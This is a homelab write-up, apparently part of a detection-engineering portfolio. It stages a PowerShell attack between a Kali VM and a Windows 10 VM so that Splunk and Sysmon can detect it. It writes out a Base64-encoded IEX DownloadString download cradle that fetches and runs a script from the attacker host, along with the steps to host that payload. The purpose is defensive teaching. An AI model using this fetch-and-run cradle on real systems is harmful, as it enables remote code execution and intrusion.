# Suspicious Powershell Detection

<br>

| Category | Details |
| :--- | :--- |
| **MITRE ATT&CK** | [T1059.001: Command and Scripting Interpreter, PowerShell](https://attack.mitre.org/techniques/T1059/001/) & [T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) |
| **Tactic** | Execution |
| **Attacker** | Kali Linux VM (`192.168.20.12`) |
| **Target** | Windows 10 VM (`192.168.20.13`) |
| **Log Source** | Sysmon, `index=sysmon` |
| **Main Events** | ID 1 (Process Creation), ID 3 (Network Connection) |

<br><br>

## Summary
From initial brute force attack, used the RDP access to run a Base64-encoded PowerShell command which downloaded a script from the Kali Linux VM and executed it in the Windows 10 VM. Splunk was then used to detect the suspicious activity using sysmon process creation logs.
* Attackers encode PowerShell commands to prevent immediately noticing malicious activity, and use `DownloadString()` to be able to use more tools without saving a file to disk (A "download cradle")
**This attack continues directly from the brute force detection**: it uses the exploited Windows 10 VM credentials from the brute force attack to be able to run suspicious powershell scripts on it, which displays a realistic attack chain

<br><br>

## Before Running...
* **Ensure Sysmon is running** (`index=sysmon`, check [Project Setup](../setup.md), part 5)
    * In PowerShell:
 ```bash
        Get-Service Sysmon64
```
* **Confirm Sysmon is sending log data to Splunk**, (check [Project Setup](../setup.md), Add-ons/Splunk Universal Forwarder)
* **Confirm a working RDP session** to the Windows VM using the account cracked in the brute force detection

<br>

* **Set up the "Malicious" Script**, which in this lab, will only collect harmless system information and serve it over a local server using this script in the Kali Linux Command Line:

```bash
mkdir -p ~/web && cd ~/web
cat > update.ps1 << 'EOF'
whoami
hostname
ipconfig
"Lab test: script ran" | Out-File "$env:TEMP\lab-test.txt"
EOF
python3 -m http.server 8080
```
    * This creates a web server running on the Kali Linux VM so that the Windows VM can download the file, which is realistic to how a real attacker would host a payload 

| Script | What it does |
| :--- | :--- |
| `mkdir -p ~/web && cd ~/web` | Creates 'web' directory inside the home folder.`-p` is to prevent any errors if the directory already exists/needs parent folders. `cd ~/web moves shell to the same root directory as the web server so they have the same root. `cd ~/web` only works if the script before `&&` works first  |
| `cat > update.ps1 >> 'EOF'` | opens file named '`update.ps1`' to be written in, and `<< 'EOF'` starts the document from **there**, which everything that's written from then on is inputted into `update.ps1` until a line contain 'EOF' is typed. |
| `whoami` | Prints the current user account on Windows executable programs |
| `hostname` | Prints the host machine's computer name on Windows executable programs|
| `ipconfig` | Prints machine's network details (IPs, subnets, gateways) on Windows executable programs |
| `"Lab test: script ran" \| Out-File "$env:TEMP\lab-test.txt"` | Saves a `.txt` file in Window's temproary folders, and writes "`Lab test: script ran`". `Out-File` is a PowerShell command saves the string into the `.txt` file. `$env:TEMP\lab-test.txt` shortcut that creates the destination path (to the users' temp folder) |
| `EOF` | Closes the `.txt` file which finishes writiing inside `updates.ps1` |
| `python3 -m http.server 8080` | Launches a Python built-in server on TCP port 8080 to serve files over | 
* This creates a web server running on the Kali Linux VM so that the Windows VM can download the file, which is realistic to how a real attacker would host a payload

### Results:
![Creating 'Malicious' Script](../images/make-powershell-script.png)

<br>

* **Encode the command** that will be ran on the target machinie, to somewhat disguise the command from first glance like a real attacker:
```bash
echo -n "IEX (New-Object Net.WebClient).DownloadString('http://192.168.20.12:8080/update.ps1')" | iconv -t UTF-16LE | base64 -w 0; echo
```
| Script | What it does |
| :--- | :--- |
| `IEX (New-Object Net.WebClient)` | "Invoke-Expression"; runs whatever text comes back from the download. `New-Object Net.WebClient` creates a .NET object which can make HTTP requests. |
| `DownloadString('http://192.168.20.12:8080/update.ps1')` | Pulls the script (`updates.ps1`) over HTTP from the web server without without having to save it to disk |
| `iconv -t UTF-16LE` \| `base64 -w 0` | Encodes the command with UTF-16LE, then to Base64 (to turn into ASCII text). `-w 0` disables line wrapping to make the encoded text one unbroken string |

<br><br>


